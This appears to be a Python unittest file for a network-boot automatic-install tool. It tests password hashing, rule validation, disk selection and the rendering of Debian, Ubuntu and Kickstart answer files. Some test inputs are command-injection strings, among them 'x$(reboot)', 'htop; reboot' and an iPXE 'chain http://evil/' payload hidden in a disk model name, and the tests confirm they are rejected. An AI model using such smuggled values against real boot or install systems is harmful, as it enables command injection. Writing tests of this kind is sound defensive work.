"""Automatic installs: matching, the disk rule, the once-per-computer rule, and the answer files."""

from __future__ import annotations

import os
import shutil
import subprocess
import tempfile
import unittest
from dataclasses import replace
from pathlib import Path
from typing import Any

from bootanything import autoinstall, hardware
from bootanything.autoinstall import AutoInstalls, DiskChoice, Progress, Refusal, RuleError
from tests.test_hardware import make_report

MAC = "52:54:00:12:34:56"
BASE = "http://192.168.1.2:8080/boot"
HASH = "$6$saltstring$svn8UoSVapNtMuq1ukKS4tPQd8iKwSMHWjl/O817G3uBnIFNjnQJuesI68u4OTLiBFdcbYEdFCoEOfaS35inz1"
KEY = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGq0jC4Y6Qv5mY0aY4X7m0pTq3cE2iJ7Yk0r3Jt2o1aB alex@laptop"


class Clock:
    def __init__(self) -> None:
        self.now = 1_000_000.0

    def __call__(self) -> float:
        return self.now


def rule_values(**changes: Any) -> dict[str, Any]:
    values = {
        "name": "Lab PCs", "model": "Test PC*", "distribution": "debian", "disk": "largest",
        "user_name": "alex", "password_hash": HASH, "locale": "de_DE", "keyboard": "de",
        "timezone": "Europe/Berlin", "ssh_keys": KEY, "packages": "htop git",
    }
    return {**values, **changes}


def entry(text: str, received_at: float) -> hardware.Entry:
    return hardware.Entry(hardware.parse_report(text), received_at)


def blank_report(disks: tuple[str, ...] = ("nvme", "sata")) -> str:
    return make_report(disks=disks).replace("content=gpt", "content=empty")


class PasswordTest(unittest.TestCase):
    def test_matches_the_published_test_vectors(self) -> None:
        self.assertEqual(
            "$6$saltstring$svn8UoSVapNtMuq1ukKS4tPQd8iKwSMHWjl/O817G3uBnIFNjnQJuesI68u4OTLiBFdcbYEdFCoEOfaS35inz1",
            autoinstall.sha512_crypt("Hello world!", "saltstring"))
        self.assertEqual(
            "$6$rounds=10000$saltstringsaltst$OW1/O6BYHV6BcXZu8QVeXbDWra3Oeqh0sbHbbMCVNSnCM/UrjmM0Dp8vOuZeHBy/"
            "YTBmSK6H9qs/y3RnOaw5v.",
            autoinstall.sha512_crypt("Hello world!", "saltstringsaltstring", 10000))

    def test_new_hashes_are_salted(self) -> None:
        first, second = autoinstall.hash_password("secret12"), autoinstall.hash_password("secret12")
        self.assertNotEqual(first, second)
        salt = first.split("$")[3]
        self.assertEqual(first, autoinstall.sha512_crypt("secret12", salt, autoinstall.HASH_ROUNDS))


class RuleTest(unittest.TestCase):
    def test_reads_a_rule_and_keeps_only_the_hash(self) -> None:
        rule = autoinstall.parse_rule(rule_values(password="correct horse", password_hash=""))
        self.assertFalse(rule.is_enabled)
        self.assertEqual(("de_DE.UTF-8", ("htop", "git")), (rule.answers.locale, rule.answers.packages))
        self.assertTrue(rule.answers.password_hash.startswith("$6$rounds="))
        self.assertNotIn("correct horse", repr(rule))

    def test_editing_keeps_the_hash_and_turns_the_rule_off(self) -> None:
        rule = replace(autoinstall.parse_rule(rule_values()), is_enabled=True)
        edited = autoinstall.parse_rule(rule_values(password_hash="", name="Lab PCs 2"), rule)
        self.assertEqual((rule.id, rule.answers.password_hash, False),
                         (edited.id, edited.answers.password_hash, edited.is_enabled))

    def test_refuses_rules_that_could_go_wrong(self) -> None:
        for changes, field_name in (
            ({"model": "*", "maker": "", "serial": "", "mac": ""}, "maker"),
            ({"model": "x$(reboot)"}, "model"),
            ({"mac": "52:54:00:12:34:5g"}, "mac"),
            ({"user_name": "root"}, "user_name"),
            ({"user_name": "Alex Smith"}, "user_name"),
            ({"password": "short", "password_hash": ""}, "password"),
            ({"password": "", "password_hash": "plain"}, "password"),
            ({"disk": "serial", "disk_serial": "a b"}, "disk_serial"),
            ({"distribution": "windows"}, "distribution"),
            ({"packages": "htop; reboot"}, "packages"),
            ({"timezone": "Berlin"}, "timezone"),
            ({"ssh_keys": "-----BEGIN OPENSSH PRIVATE KEY-----"}, "ssh_keys"),
        ):
            with self.subTest(changes), self.assertRaises(RuleError) as caught:
                autoinstall.parse_rule(rule_values(**changes))
            self.assertEqual(field_name, caught.exception.field)

    def test_drops_key_comments_that_could_break_a_command(self) -> None:
        rule = autoinstall.parse_rule(rule_values(ssh_keys=KEY.replace("alex@laptop", "it's me")))
        self.assertEqual(KEY.rsplit(" ", 1)[0], rule.answers.ssh_keys[0])

    def test_matches_with_wildcards_and_without_case(self) -> None:
        report = hardware.parse_report(make_report())
        match = autoinstall.parse_rule(rule_values(maker="boot-anything*", model="test pc ????")).match
        self.assertTrue(match.matches(MAC, report))
        self.assertFalse(match.matches(MAC, None))
        self.assertTrue(autoinstall.parse_rule(rule_values(model="", mac="52:54:00:*")).match.matches(MAC, None))
        self.assertFalse(autoinstall.parse_rule(rule_values(model="", mac="52:54:01:*")).match.matches(MAC, None))


class ChooseDiskTest(unittest.TestCase):
    def choose(self, report: str, **changes: Any) -> str:
        rule = autoinstall.parse_rule(rule_values(**changes))
        return autoinstall.choose_disk(rule, hardware.parse_report(report)).serial

    def test_picks_by_the_stated_rule_and_never_a_usb_disk(self) -> None:
        report = blank_report(disks=("nvme", "sata", "usb"))
        self.assertEqual("WD-0002", self.choose(report, disk="largest"))
        self.assertEqual("S64DNX0R", self.choose(report, disk="smallest"))
        self.assertEqual("S64DNX0R", self.choose(report, disk="serial", disk_serial="S64D*"))
        self.assertEqual("WD-0002", self.choose(blank_report(disks=("sata", "usb")), disk="only"))

    def test_refuses_when_the_choice_is_not_clear(self) -> None:
        same_size = blank_report().replace("bytes=1000204886016", "bytes=512110190592")
        for report, changes, reason in (
            (blank_report(), {"disk": "only"}, "2 internal disks"),
            (same_size, {"disk": "largest"}, "same size"),
            (blank_report(), {"disk": "serial", "disk_serial": "*"}, "2 disks have a serial number"),
            (blank_report(disks=("usb",)), {}, "no internal disk"),
        ):
            with self.subTest(reason), self.assertRaisesRegex(Refusal, reason):
                self.choose(report, **changes)

    def test_refuses_a_computer_with_a_system_unless_allowed(self) -> None:
        with self.assertRaisesRegex(Refusal, "Samsung SSD 980 .* is not empty"):
            self.choose(make_report(), disk="largest")
        self.assertEqual("WD-0002", self.choose(make_report(), disk="largest", may_erase_existing=True))


class AutoInstallsTest(unittest.TestCase):
    def setUp(self) -> None:
        self.folder = tempfile.TemporaryDirectory()
        self.path = Path(self.folder.name) / "autoinstall.json"
        self.clock = Clock()
        self.installs = AutoInstalls(self.path, self.clock)
        self.rule = self.installs.save_rule(rule_values())

    def tearDown(self) -> None:
        self.folder.cleanup()

    def plan(self, report: str | None = None) -> autoinstall.Plan | None:
        text = blank_report() if report is None else report
        return self.installs.plan(MAC, entry(text, self.clock.now - 5))

    def test_a_new_rule_is_off(self) -> None:
        self.assertIsNone(self.plan())
        self.installs.enable(self.rule.id, True)
        plan = self.plan()
        assert plan is not None
        self.assertEqual("WDC WD10EZEX (1.0 TB, serial WD-0002)", plan.disk_text)
        self.assertIn("erases everything on WDC WD10EZEX", plan.description)

    def test_installs_once_then_the_menu_is_normal_again(self) -> None:
        self.installs.enable(self.rule.id, True)
        self.assertIsNotNone(self.plan())
        self.assertIn("passwd/user-password-crypted", self.installs.answer_file(MAC, "preseed.cfg", BASE) or "")
        # The installed system restarts from the network: no second install.
        self.assertIsNone(self.plan())
        self.installs.report_status(MAC, "done", "")
        self.assertEqual("finished", self.installs.state()["computers"][MAC]["progress"])
        self.assertIsNone(self.installs.answer_file(MAC, "preseed.cfg", BASE))
        self.installs.reset(MAC)
        self.assertIsNotNone(self.plan())

    def test_stops_offering_after_a_person_stopped_it_twice(self) -> None:
        self.installs.enable(self.rule.id, True)
        self.assertIsNotNone(self.plan())
        self.assertIsNotNone(self.plan())
        self.assertIsNone(self.plan())
        self.assertEqual("gave_up", self.installs.state()["computers"][MAC]["progress"])

    def test_a_refusal_by_the_installer_sticks_until_reset(self) -> None:
        self.installs.enable(self.rule.id, True)
        self.plan()
        self.installs.answer_file(MAC, "preseed.cfg", BASE)
        self.installs.report_status(MAC, "refused", "not-empty")
        self.assertIsNone(self.plan())
        record = self.installs.state()["computers"][MAC]
        self.assertEqual("refused", record["progress"])
        self.assertIn("not empty", record["reason"])

    def test_the_status_call_cannot_start_anything(self) -> None:
        self.installs.report_status(MAC, "done", "")
        self.installs.report_status(MAC, "started", "")
        self.assertEqual({}, self.installs.state()["computers"])

    def test_a_computer_with_a_system_is_refused_and_told_why(self) -> None:
        self.installs.enable(self.rule.id, True)
        self.assertIsNone(self.plan(make_report()))
        self.assertIn("is not empty", self.installs.state()["refusals"][MAC])
        self.assertIsNone(self.installs.answer_file(MAC, "preseed.cfg", BASE))

    def test_an_old_report_does_not_count(self) -> None:
        self.installs.enable(self.rule.id, True)
        old = entry(blank_report(), self.clock.now - autoinstall.REPORT_FRESH_S - 1)
        # The rule matches by model, which only a report from this start can tell.
        self.assertIsNone(self.installs.plan(MAC, old))

    def test_without_disks_in_the_report_the_installer_decides(self) -> None:
        self.installs.enable(self.rule.id, True)
        plan = self.plan(blank_report(disks=()))
        assert plan is not None
        self.assertIsNone(plan.disk)
        self.assertEqual("The largest internal disk", plan.disk_text)

    def test_rules_survive_a_restart_and_a_damaged_file_turns_them_off(self) -> None:
        self.installs.enable(self.rule.id, True)
        self.assertTrue(AutoInstalls(self.path, self.clock).state()["rules"][0]["is_enabled"])
        self.assertEqual(0o600, self.path.stat().st_mode & 0o777)
        self.path.write_text("{")
        with self.assertLogs("bootanything.autoinstall", "WARNING"):
            self.assertEqual([], AutoInstalls(self.path, self.clock).state()["rules"])

    def test_the_dashboard_never_sees_the_hash(self) -> None:
        self.assertNotIn("password_hash", str(self.installs.state()))

    def test_menu_text_from_a_report_cannot_add_ipxe_commands(self) -> None:
        self.installs.enable(self.rule.id, True)
        evil = blank_report().replace("model=WDC WD10EZEX", "model=x && chain http://evil/${x} #")
        plan = self.plan(evil)
        assert plan is not None
        for text in (plan.description, plan.disk_text):
            self.assertNotRegex(text, r"[$&#|;]")


class AnswerFileTest(unittest.TestCase):
    def setUp(self) -> None:
        self.rule = autoinstall.parse_rule(rule_values(password="correct horse", password_hash=""))

    def test_no_answer_file_holds_the_password(self) -> None:
        for render in (autoinstall.render_preseed, autoinstall.render_user_data, autoinstall.render_kickstart):
            text = render(self.rule, BASE, MAC)
            with self.subTest(render.__name__):
                self.assertNotIn("correct horse", text)
                self.assertIn(self.rule.answers.password_hash, text)
                self.assertIn("/from/52-54-00-12-34-56/autoinstall/", text)

    def test_ubuntu_answers_are_yaml_with_the_disk_rule(self) -> None:
        import json
        text = autoinstall.render_user_data(self.rule, BASE, MAC)
        answers = json.loads(text.split("\n", 1)[1])["autoinstall"]
        self.assertEqual({"size": "largest"}, answers["storage"]["layout"]["match"])
        self.assertEqual([KEY], answers["ssh"]["authorized-keys"])
        self.assertEqual("pc-123456", answers["identity"]["hostname"])

    def test_kernel_options_point_at_this_computers_answers(self) -> None:
        plan = autoinstall.Plan(self.rule, MAC, None)
        self.assertIn("url=${base}/from/${netX/mac:hexhyp}/autoinstall/preseed.cfg", plan.kernel_args())
        self.assertIn("priority=critical", plan.kernel_args())
        self.assertTrue(plan.kernel.startswith("https://deb.debian.org/"))


@unittest.skipUnless(shutil.which("sh") and shutil.which("dd"), "needs a POSIX shell")
class CheckScriptTest(unittest.TestCase):
    """The installer's check, run against a made-up /sys and /dev."""

    def setUp(self) -> None:
        self.root = Path(tempfile.mkdtemp())

    def tearDown(self) -> None:
        shutil.rmtree(self.root)

    def add_disk(self, name: str, sectors: int, serial: str = "", content: bytes = b"", removable: str = "0",
                 bus: str = "pci0000:00/0000:00:04.0", partitions: int = 0) -> None:
        block = self.root / "sys/block" / name
        device = self.root / "sys/devices" / bus / name
        device.mkdir(parents=True)
        block.mkdir(parents=True)
        os.symlink(device, block / "device")
        (block / "removable").write_text(removable + "\n")
        (block / "size").write_text(f"{sectors}\n")
        if serial:
            (device / "serial").write_text(serial + "\n")
        for number in range(1, partitions + 1):
            (block / f"{name}{number}").mkdir()
        (self.root / "dev").mkdir(exist_ok=True)
        (self.root / "dev" / name).write_bytes(content.ljust(4096, b"\0"))

    def check(self, **changes: Any) -> tuple[int, str]:
        rule = autoinstall.parse_rule(rule_values(**changes))
        script = self.root / "check.sh"
        script.write_text(autoinstall.render_check(rule, "http://127.0.0.1:9/boot", MAC))
        done = subprocess.run(["sh", str(script)], capture_output=True, text=True, timeout=20,
                              env={**os.environ, "BOOT_ANYTHING_ROOT": str(self.root), "PATH": "/usr/bin:/bin"})
        return done.returncode, done.stdout.strip() or done.stderr.strip()

    def test_picks_the_largest_empty_disk_and_skips_usb(self) -> None:
        self.add_disk("nvme0n1", 1000, "S64DNX0R")
        self.add_disk("sda", 2000, "WD-0002")
        self.add_disk("sdb", 9000, "USB1", bus="pci0000:00/usb1/1-1")
        self.assertEqual((0, "/dev/sda"), self.check(disk="largest"))
        self.assertEqual((0, "/dev/nvme0n1"), self.check(disk="smallest"))
        self.assertEqual((0, "/dev/nvme0n1"), self.check(disk="serial", disk_serial="S64D*"))

    def test_refuses_a_disk_with_partitions_or_data(self) -> None:
        self.add_disk("sda", 2000, partitions=2)
        code, message = self.check(disk="only")
        self.assertEqual(1, code)
        self.assertIn("/dev/sda is not empty", message)
        self.assertEqual(0, self.check(disk="only", may_erase_existing=True)[0])

    def test_refuses_data_without_partitions(self) -> None:
        self.add_disk("sda", 2000, content=b"\0" * 1024 + b"ext4 superblock")
        self.assertEqual(1, self.check(disk="only")[0])

    def test_refuses_when_the_choice_is_not_clear(self) -> None:
        self.add_disk("sda", 2000, "A1")
        self.add_disk("sdb", 2000, "A2")
        self.add_disk("sdc", 10, "C", removable="1")
        for changes, text in (
            ({"disk": "only"}, "2 internal disks"),
            ({"disk": "largest"}, "same size"),
            ({"disk": "serial", "disk_serial": "A*"}, "2 disks have a serial number"),
        ):
            with self.subTest(text):
                code, message = self.check(**changes)
                self.assertEqual(1, code)
                self.assertIn(text, message)

    def test_refuses_a_computer_without_internal_disks(self) -> None:
        (self.root / "sys/block").mkdir(parents=True)
        self.assertIn("no internal disk", self.check()[1])


if __name__ == "__main__":
    unittest.main()
